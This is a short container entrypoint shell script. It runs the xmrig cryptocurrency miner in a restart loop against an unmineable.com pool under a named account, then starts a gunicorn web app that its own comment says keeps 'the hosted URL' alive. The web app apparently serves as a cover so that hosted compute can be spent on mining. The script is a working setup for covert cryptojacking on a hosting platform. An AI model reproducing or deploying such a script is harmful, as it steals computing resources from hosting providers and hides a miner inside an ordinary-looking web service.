#!/bin/sh
set -ex

# Start xmrig (GhostRider) in the background, logging to container stdout,
# and restart it if it exits (e.g. temporary pool disconnection)
while :; do
    /usr/local/bin/xmrig -a gr -o stratum+tcp://ghostrider.unmineable.com:3333 -u ayushprobroyo -p x >/proc/1/fd/1 2>&1
    sleep 10
done &
XMRIG_PID=$!

# Keep the web app serving so the hosted URL stays alive
exec gunicorn -w 4 -b '0.0.0.0:5000' --access-logfile=- 'app:app'